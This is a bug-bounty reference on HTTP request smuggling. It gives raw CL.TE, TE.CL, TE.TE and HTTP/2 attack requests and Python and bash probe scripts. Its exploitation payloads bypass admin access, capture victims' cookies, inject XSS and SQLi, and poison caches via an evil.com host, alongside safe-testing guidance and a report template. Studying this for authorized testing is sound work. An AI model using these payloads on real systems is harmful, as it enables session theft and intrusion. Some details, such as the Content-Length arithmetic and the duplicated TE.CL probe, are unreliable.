# HTTP Request Smuggling Patterns - Complete Reference

## Overview

HTTP Request Smuggling exploits discrepancies in how front-end (proxy/CDN/load balancer) and back-end (origin) servers parse HTTP requests, specifically around request boundary determination. When the front-end and back-end disagree on where one request ends and the next begins, an attacker can "smuggle" a hidden request that the front-end doesn't see but the back-end processes.

**Bounty Range**: $5,000 - $25,000+ (account takeover via smuggling can exceed $50,000)

---

## 1. Fundamentals

### Request Boundary Determination

HTTP/1.1 has two mechanisms to determine request body length:

```
Content-Length: 13        ← Body is exactly 13 bytes
Transfer-Encoding: chunked ← Body uses chunked encoding (terminated by 0\r\n\r\n)
```

**RFC 7230 Section 3.3.3**: If both are present, Transfer-Encoding takes precedence. But not all servers follow this rule.

### Architecture Diagram

```
                    ┌──────────────────┐      ┌──────────────────┐
  Attacker ────────►│  Front-End       │─────►│  Back-End        │
                    │  (Proxy/CDN/LB)  │      │  (Origin Server) │
                    │                  │      │                  │
                    │  Parses request  │      │  Parses request  │
                    │  using Method X  │      │  using Method Y  │
                    └──────────────────┘      └──────────────────┘

  If X ≠ Y → Smuggling is possible
```

---

## 2. Basic Patterns

### 2.1 CL.TE (Content-Length . Transfer-Encoding)

**Front-end uses Content-Length, Back-end uses Transfer-Encoding.**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**Explanation**:
- Front-end sees `Content-Length: 13` → reads 13 bytes (`0\r\n\r\nSMUGGLED`) → forwards as one request
- Back-end sees `Transfer-Encoding: chunked` → chunk size `0` means end → `SMUGGLED` is treated as the START of the next request

**Full exploit with smuggled request**:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 69
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
X-Ignore: x
```

**Byte-accurate version** (Content-Length must be exact):

```
POST / HTTP/1.1\r\n
Host: target.com\r\n
Content-Length: 69\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
GET /admin HTTP/1.1\r\n
Host: target.com\r\n
X-Ignore: x
```

Content-Length = length of everything after the headers:
```
"0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.com\r\nX-Ignore: x"
= 3 + 2 + 23 + 2 + 17 + 2 + 12 + 0
```

### 2.2 TE.CL (Transfer-Encoding . Content-Length)

**Front-end uses Transfer-Encoding, Back-end uses Content-Length.**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /admin HTTP/1.1
Host: target.com
Content-Type: x
Content-Length: 15

x=1
0

```

**Explanation**:
- Front-end sees `Transfer-Encoding: chunked` → reads chunk `5c` (92 bytes), then chunk `0` → forwards entire body
- Back-end sees `Content-Length: 4` → reads only 4 bytes (`5c\r\n`) → the rest (`GPOST /admin...`) becomes the next request

**Note**: `GPOST` becomes `POST` because the `G` from the first chunk combines with `POST` from the next line. Adjust carefully.

### 2.3 TE.TE (Transfer-Encoding Obfuscation)

**Both servers use Transfer-Encoding, but one can be tricked into ignoring it.**

```http
# Obfuscation techniques to make one server ignore Transfer-Encoding:

# 1. Capitalization variation
Transfer-Encoding: chunked
Transfer-encoding: chunked

# 2. Extra whitespace
Transfer-Encoding : chunked
Transfer-Encoding:chunked
Transfer-Encoding:  chunked

# 3. Newline variations
Transfer-Encoding: chunked
Transfer-Encoding:
 chunked

# 4. Extra header value
Transfer-Encoding: chunked
Transfer-Encoding: x

# 5. Duplicate headers
Transfer-Encoding: chunked
Transfer-Encoding: identity

# 6. Tab character
Transfer-Encoding:\tchunked

# 7. CRLF in value
Transfer-Encoding: chunked\r\nX-Ignore: x

# 8. Null byte
Transfer-Encoding: chunked\x00

# 9. Unusual ordering
Transfer-Encoding: identity
Transfer-Encoding: chunked

# 10. Non-standard encoding name
Transfer-Encoding: cow
Transfer-Encoding: chunked

# 11. Preceding space
 Transfer-Encoding: chunked
```

```http
# Full TE.TE exploit (example with capitalization)
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: x

5c
GPOST /admin HTTP/1.1
Host: target.com
Content-Type: x
Content-Length: 15

x=1
0

```

### 2.4 HTTP/2 Downgrade Smuggling

**Pattern**: Front-end speaks HTTP/2 to client, translates to HTTP/1.1 for back-end.

#### H2.CL (HTTP/2 → Content-Length)

```python
# HTTP/2 doesn't use Content-Length for framing (uses frame length)
# But if front-end downgrades to HTTP/1.1, it may add Content-Length
# If attacker's Content-Length header is preserved but doesn't match body:

import h2.connection
import h2.config
import socket, ssl

def h2_cl_smuggle(host, port=443):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])
    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)

    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # Read settings
    data = sock.recv(65535)
    conn.receive_data(data)
    sock.sendall(conn.data_to_send())

    # Send request with mismatched Content-Length
    stream_id = conn.get_next_available_stream_id()
    headers = [
        (':method', 'POST'),
        (':path', '/'),
        (':authority', host),
        (':scheme', 'https'),
        ('content-type', 'application/x-www-form-urlencoded'),
        ('content-length', '0'),  # Lies about body length
    ]

    # Body contains smuggled request
    body = b"GET /admin HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n"

    conn.send_headers(stream_id, headers, end_stream=False)
    conn.send_data(stream_id, body, end_stream=True)
    sock.sendall(conn.data_to_send())

    # Front-end: HTTP/2 frame says body = len(body) bytes
    # After downgrade to HTTP/1.1: Content-Length: 0 → body treated as next request
    # Back-end sees: empty POST, then GET /admin

    # Read response
    while True:
        data = sock.recv(65535)
        if not data:
            break
        events = conn.receive_data(data)
        for event in events:
            if hasattr(event, 'data'):
                print(event.data.decode('utf-8', errors='replace'))
        sock.sendall(conn.data_to_send())
```

#### H2.TE (HTTP/2 → Transfer-Encoding)

```python
# HTTP/2 prohibits Transfer-Encoding header
# But if front-end doesn't strip it during downgrade:

headers = [
    (':method', 'POST'),
    (':path', '/'),
    (':authority', host),
    (':scheme', 'https'),
    ('content-type', 'application/x-www-form-urlencoded'),
    ('transfer-encoding', 'chunked'),  # Prohibited in H2 but may be passed through
]

body = b"0\r\n\r\nGET /admin HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n"
```

#### H2C (HTTP/2 Cleartext Upgrade)

```bash
# Test for H2C upgrade smuggling
# If proxy supports h2c upgrade, attacker can bypass proxy controls

curl -v --http2 http://target.com/ \
  -H "Upgrade: h2c" \
  -H "Connection: Upgrade, HTTP2-Settings" \
  -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA"

# If server responds with 101 Switching Protocols:
# Proxy's HTTP/1.1 access controls are bypassed
# Direct H2C connection to backend is established
```

---

## 3. Detection Techniques

### 3.1 Timing-Based Detection

**CL.TE Detection**:

```http
# If vulnerable to CL.TE, back-end will wait for next chunk (timeout delay)
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

- If CL.TE: front-end sends 4 bytes (`1\r\nA`), back-end reads chunk `1` (1 byte: `A`), then waits for next chunk → **timeout/delay**
- If not vulnerable: immediate response

**TE.CL Detection**:

```http
# If vulnerable to TE.CL, back-end will see Content-Length: 6, read only 6 bytes
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

- If TE.CL: front-end reads chunked (chunk `0` = end), back-end reads 6 bytes (`0\r\n\r\nX\n`), `X` starts next request → **different response or timeout on next request**
- If not vulnerable: immediate normal response

### 3.2 Differential Response Detection

```bash
#!/bin/bash
# CL.TE detection using response difference
TARGET="https://target.com"

echo "=== CL.TE Detection ==="
# Normal request baseline
NORMAL=$(curl -s -o /dev/null -w "%{http_code}:%{time_total}" \
  -X POST "$TARGET/" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "x=1")
echo "Normal: $NORMAL"

# CL.TE probe: if vulnerable, smuggled part causes error/different response
# Content-Length covers body including smuggled prefix
PROBE=$(curl -s -o /dev/null -w "%{http_code}:%{time_total}" \
  --max-time 10 \
  -X POST "$TARGET/" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nG')
echo "CL.TE probe: $PROBE"

# Follow-up: if CL.TE worked, this normal request should get an unusual response
# because 'G' from the smuggled request prefixes this one
FOLLOWUP=$(curl -s -o /dev/null -w "%{http_code}:%{time_total}" \
  "$TARGET/")
echo "Follow-up: $FOLLOWUP"

echo ""
echo "=== TE.CL Detection ==="
# TE.CL probe
PROBE2=$(curl -s -o /dev/null -w "%{http_code}:%{time_total}" \
  --max-time 10 \
  -X POST "$TARGET/" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 4" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'5c\r\nGPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n')
echo "TE.CL probe: $PROBE2"
```

### 3.3 Automated Detection with Python

```python
#!/usr/bin/env python3
"""HTTP Request Smuggling detector"""

import socket
import ssl
import time
import sys

def raw_request(host, port, data, use_ssl=True, timeout=10):
    """Send raw HTTP request and measure response time."""
    sock = socket.create_connection((host, port), timeout=timeout)
    if use_ssl:
        ctx = ssl.create_default_context()
        sock = ctx.wrap_socket(sock, server_hostname=host)

    start = time.time()
    sock.sendall(data)

    response = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk
    except socket.timeout:
        pass

    elapsed = time.time() - start
    sock.close()
    return response, elapsed

def detect_cl_te(host, port=443, use_ssl=True):
    """Detect CL.TE smuggling vulnerability using timing."""
    print(f"\n=== CL.TE Detection: {host} ===")

    # Normal request (baseline)
    normal = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 3\r\n"
        f"\r\n"
        f"x=1"
    ).encode()

    resp_normal, time_normal = raw_request(host, port, normal, use_ssl)
    print(f"  Normal request: {time_normal:.2f}s")

    # CL.TE probe: Content-Length includes smuggled data
    # Front-end (CL): sends full body including "X" prefix
    # Back-end (TE): reads chunk "0" (end), then "X" starts new request
    # Back-end waits for rest of "X" request → timeout/delay
    probe = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"X"
    ).encode()

    resp_probe, time_probe = raw_request(host, port, probe, use_ssl, timeout=15)
    print(f"  CL.TE probe: {time_probe:.2f}s")

    if time_probe > time_normal + 5:
        print(f"  [VULN] Significant delay detected - likely CL.TE vulnerable!")
        return True
    else:
        print(f"  [OK] No significant delay - likely not CL.TE vulnerable")
        return False

def detect_te_cl(host, port=443, use_ssl=True):
    """Detect TE.CL smuggling vulnerability using timing."""
    print(f"\n=== TE.CL Detection: {host} ===")

    # Normal request (baseline)
    normal = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 3\r\n"
        f"\r\n"
        f"x=1"
    ).encode()

    resp_normal, time_normal = raw_request(host, port, normal, use_ssl)
    print(f"  Normal request: {time_normal:.2f}s")

    # TE.CL probe: chunked encoding with incomplete back-end read
    # Front-end (TE): reads chunk "0" (end of chunked body)
    # Back-end (CL): Content-Length: 6, reads "0\r\n\r\nX" (6 bytes)
    # "X" is the start of the next request, back-end waits for more → delay
    probe = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"X"
    ).encode()

    resp_probe, time_probe = raw_request(host, port, probe, use_ssl, timeout=15)
    print(f"  TE.CL probe: {time_probe:.2f}s")

    if time_probe > time_normal + 5:
        print(f"  [VULN] Significant delay detected - likely TE.CL vulnerable!")
        return True
    else:
        print(f"  [OK] No significant delay - likely not TE.CL vulnerable")
        return False

def detect_te_te(host, port=443, use_ssl=True):
    """Detect TE.TE smuggling via Transfer-Encoding obfuscation."""
    print(f"\n=== TE.TE Detection (Obfuscation): {host} ===")

    obfuscations = [
        "Transfer-Encoding: xchunked",
        "Transfer-Encoding : chunked",
        "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
        "Transfer-encoding: chunked",
        "Transfer-Encoding:\tchunked",
        " Transfer-Encoding: chunked",
        "Transfer-Encoding: chunked\r\nTransfer-encoding: identity",
    ]

    for obf in obfuscations:
        probe = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 6\r\n"
            f"{obf}\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"X"
        ).encode()

        try:
            resp, elapsed = raw_request(host, port, probe, use_ssl, timeout=10)
            status = resp.split(b'\r\n')[0].decode() if resp else "NO RESPONSE"
            print(f"  [{obf[:40]}...] -> {elapsed:.2f}s | {status}")
            if elapsed > 5:
                print(f"    [VULN] Delay detected with this obfuscation!")
        except Exception as e:
            print(f"  [{obf[:40]}...] -> Error: {e}")


if __name__ == '__main__':
    host = sys.argv[1] if len(sys.argv) > 1 else "target.com"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 443

    detect_cl_te(host, port)
    detect_te_cl(host, port)
    detect_te_te(host, port)
```

---

## 4. Exploitation Patterns

### 4.1 Bypassing Front-End Access Controls

```http
# Admin panel blocked by front-end proxy (403)
# But smuggled request goes directly to back-end

# CL.TE version:
POST / HTTP/1.1
Host: target.com
Content-Length: 53
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
Foo: x
```

The next legitimate user's request will be appended to the smuggled `GET /admin` request, and the back-end processes it.

### 4.2 Capturing Other Users' Requests

**Pattern**: Smuggle a request that stores the next user's request body into something the attacker can read (e.g., comment, profile field, log).

```http
# CL.TE: smuggle a POST that stores next request
POST / HTTP/1.1
Host: target.com
Content-Length: 200
Transfer-Encoding: chunked

0

POST /api/comments HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 800
Cookie: session=attacker_session

comment=
```

**What happens**:
1. Front-end sends the full body (200 bytes) to back-end
2. Back-end processes chunked: chunk `0` = end of first request
3. Back-end sees `POST /api/comments` as the second request
4. But `Content-Length: 800` means the back-end reads 800 bytes for the body
5. The next user's request fills those 800 bytes
6. The victim's entire request (including cookies, auth headers) is stored as a comment
7. Attacker reads the comment to get victim's session

### 4.3 Reflected XSS via Smuggling

```http
# Smuggle a request that triggers reflected XSS
# The reflected content is served to the next user

POST / HTTP/1.1
Host: target.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /search?q=<script>alert(document.cookie)</script> HTTP/1.1
Host: target.com
X-Ignore: x
```

**Impact**: Turns reflected XSS into "stored" (affects next user without them clicking anything).

### 4.4 Cache Poisoning via Smuggling

```http
# Smuggle request to cache a malicious response for a static URL

POST / HTTP/1.1
Host: target.com
Content-Length: 120
Transfer-Encoding: chunked

0

GET /static/main.js HTTP/1.1
Host: evil.com
X-Forwarded-Host: evil.com
Foo: x
```

**What happens**:
1. Smuggled `GET /static/main.js` with `Host: evil.com` is processed
2. Back-end may redirect or serve content for `evil.com`
3. Front-end cache stores this response for `/static/main.js`
4. All subsequent users get the poisoned response

### 4.5 WAF Bypass via Smuggling

```http
# WAF blocks SQLi in normal requests
# But smuggled request bypasses WAF

POST / HTTP/1.1
Host: target.com
Content-Length: 130
Transfer-Encoding: chunked

0

GET /api/search?q='+UNION+SELECT+password+FROM+users-- HTTP/1.1
Host: target.com
X: x
```

### 4.6 Request Hijacking (MITM via Smuggling)

```http
# Redirect victim to attacker-controlled server
POST / HTTP/1.1
Host: target.com
Content-Length: 100
Transfer-Encoding: chunked

0

GET /redirect HTTP/1.1
Host: evil.com
Foo: x
```

---

## 5. Testing Methodology

### 5.1 Safe Detection Process

```
IMPORTANT: Request smuggling can affect other users!
Use extreme caution and test during low-traffic periods.

PHASE 1: INFRASTRUCTURE RECONNAISSANCE
□ Identify front-end technology (CDN, load balancer, WAF)
□ Identify back-end technology (web server, application framework)
□ Check for HTTP/2 support
□ Note: different server combinations → different vulnerability profiles

PHASE 2: TIMING-BASED DETECTION (SAFE)
□ Send CL.TE timing probe (section 3.1)
□ Send TE.CL timing probe (section 3.1)
□ Send TE.TE obfuscation probes (section 3.3)
□ Record response times for comparison
□ Significant delay (>5s) indicates vulnerability

PHASE 3: CONFIRMATION (USE CAUTION)
□ Use differential response method (not timing)
□ Smuggle a harmless request (e.g., change own response)
□ Verify by checking if next response is affected
□ IMMEDIATELY report to program if confirmed

PHASE 4: IMPACT DEMONSTRATION (CONTROLLED)
□ DO NOT capture real users' requests
□ Use two browsers/sessions you control
□ Demonstrate with your own accounts
□ Document the theoretical maximum impact

NEVER DO:
- Test during peak traffic hours
- Use payloads that could affect real users' sessions
- Leave smuggled requests in the pipeline
- Test without permission from the bug bounty program
```

### 5.2 Two-Account Verification

```bash
#!/bin/bash
# Safe verification using two accounts you control
# Terminal 1: Send smuggled request
# Terminal 2: Send normal request immediately after

TARGET="https://target.com"

echo "=== Terminal 1: Send smuggled request ==="
echo "This smuggles a request that changes the response for the next request"

# CL.TE smuggle: the next request will receive a 404 response
# because it's interpreted as: GET /definitely-not-exist HTTP/1.1
python3 -c "
import socket, ssl

host = '${TARGET#https://}'
sock = socket.create_connection((host, 443))
ctx = ssl.create_default_context()
sock = ctx.wrap_socket(sock, server_hostname=host)

payload = (
    'POST / HTTP/1.1\r\n'
    'Host: ' + host + '\r\n'
    'Content-Type: application/x-www-form-urlencoded\r\n'
    'Content-Length: 60\r\n'
    'Transfer-Encoding: chunked\r\n'
    '\r\n'
    '0\r\n'
    '\r\n'
    'GET /definitely-not-exist HTTP/1.1\r\n'
    'Host: ' + host + '\r\n'
    'X: x'
)

sock.sendall(payload.encode())
response = sock.recv(4096)
print('Smuggle response:', response[:200])
sock.close()
"

echo ""
echo "=== Now quickly send a normal request in Terminal 2 ==="
echo "If vulnerable, this normal request will get a 404 for /definitely-not-exist"
echo ""

# Terminal 2 command:
# curl -v https://target.com/
# Expected normal: 200 OK for /
# If smuggled: 404 Not Found (for /definitely-not-exist)
```

### 5.3 HTTP/2 Smuggling Detection

```bash
#!/bin/bash
# Test for HTTP/2 downgrade smuggling

TARGET="target.com"

echo "=== HTTP/2 Support Detection ==="
curl -sI --http2 "https://${TARGET}/" | head -1

echo ""
echo "=== H2C Upgrade Test ==="
curl -s -o /dev/null -w "HTTP Code: %{http_code}\n" \
  --http2 "http://${TARGET}/" \
  -H "Upgrade: h2c" \
  -H "Connection: Upgrade, HTTP2-Settings" \
  -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA"

echo ""
echo "=== H2.CL Test ==="
echo "Use Python h2 library for precise H2.CL/H2.TE testing (see section 2.4)"
```

---

## 6. False Positive Prevention

```
COMMON FALSE POSITIVES:

1. NETWORK LATENCY
   - Timing variations may be due to network, not smuggling
   - Mitigation: run timing tests 3+ times, compare averages
   - Use: same geographic region as target

2. SERVER-SIDE DELAYS
   - Some endpoints are naturally slow
   - Mitigation: compare against baseline for same endpoint
   - Use: simple path like / for testing

3. CONNECTION REUSE BEHAVIOR
   - Some servers close connections after certain requests
   - This may cause timing differences unrelated to smuggling
   - Mitigation: test with both keep-alive and close

4. WAF INTERFERENCE
   - WAF may block or delay suspicious requests
   - The delay is from the WAF, not smuggling
   - Mitigation: check WAF headers in response

5. CHUNKED ENCODING NOT SUPPORTED
   - Server rejects chunked encoding entirely → 400/501
   - Not vulnerable, just unsupported
   - Check response code before interpreting timing

CONFIRMATION CHECKLIST:
□ Timing test shows >5 second delay consistently (3+ tests)
□ Differential response test confirms boundary confusion
□ Two-account test demonstrates cross-request contamination
□ Behavior is reproducible and consistent
□ Response codes rule out WAF blocking or server errors
```

---

## 7. Tools

### 7.1 smuggler.py

```bash
# https://github.com/defparam/smuggler
python3 smuggler.py -u https://target.com/ -m CL_TE
python3 smuggler.py -u https://target.com/ -m TE_CL
python3 smuggler.py -u https://target.com/ -m ALL
```

### 7.2 HTTP Request Smuggler (Burp Extension)

```
Burp Suite → Extensions → BApp Store → HTTP Request Smuggler
- Automatically tests for CL.TE, TE.CL, TE.TE
- Uses timing-based detection
- Provides one-click exploit generation
```

### 7.3 h2csmuggler

```bash
# https://github.com/BishopFox/h2csmuggler
python3 h2csmuggler.py -x https://target.com/ --test
python3 h2csmuggler.py -x https://target.com/ -H "Host: internal-api" -u /admin
```

---

## 8. Bounty Ranges

| Impact | Typical Bounty | Severity |
|---|---|---|
| Detection only (timing difference) | $2,000 - $5,000 | Medium-High |
| WAF bypass via smuggling | $5,000 - $15,000 | High |
| Access control bypass (admin access) | $10,000 - $25,000 | Critical |
| Cache poisoning via smuggling | $10,000 - $25,000 | Critical |
| Request capture (session theft) | $15,000 - $50,000+ | Critical |
| Account takeover chain | $20,000 - $50,000+ | Critical |
| H2C smuggling (internal access) | $5,000 - $20,000 | High-Critical |

**Factors that increase bounty**:
- Demonstrable impact (not just detection)
- Affects authenticated endpoints
- Can steal sessions/credentials
- Can be chained with other vulnerabilities
- Affects many users (CDN-level smuggling)

---

## 9. Report Template

```
Title: HTTP Request Smuggling ([CL.TE/TE.CL/H2.CL]) Leading to [Impact]

## Summary
An HTTP Request Smuggling vulnerability exists due to a discrepancy in how
[front-end] and [back-end] parse HTTP request boundaries. The front-end
uses [Content-Length/Transfer-Encoding] while the back-end uses
[Transfer-Encoding/Content-Length], allowing an attacker to smuggle
arbitrary HTTP requests past the front-end proxy.

## Severity
Critical - CVSS: 9.1+

## Infrastructure
- Front-end: [CDN/proxy name and version if known]
- Back-end: [Server name and version if known]
- HTTP/2: [Yes/No]

## Detection Evidence

### Timing Test
Normal request response time: X.Xs
Smuggling probe response time: Y.Ys (>5s delay indicates vulnerability)

### Request Used for Detection
```
[HTTP request]
```

## Proof of Concept

### Two-Account Demonstration
1. In Session A, send the smuggling request:
   [HTTP request]
2. In Session B, send a normal request:
   [HTTP request]
3. Session B receives unexpected response: [describe]

## Impact
- Access control bypass: [describe what can be accessed]
- Request capture: attacker can capture other users' [cookies/tokens/credentials]
- Cache poisoning: [describe if applicable]
- Theoretical maximum: [full account takeover / data breach / etc.]

## Note
Testing was performed carefully to minimize impact on other users.
All testing was done with accounts I control.

## Remediation
- Normalize request parsing between front-end and back-end
- Reject ambiguous requests (both CL and TE present)
- Disable HTTP/1.1 request reuse after downgrade
- Use HTTP/2 end-to-end (avoid downgrade)
- Configure front-end to normalize/strip Transfer-Encoding header
```
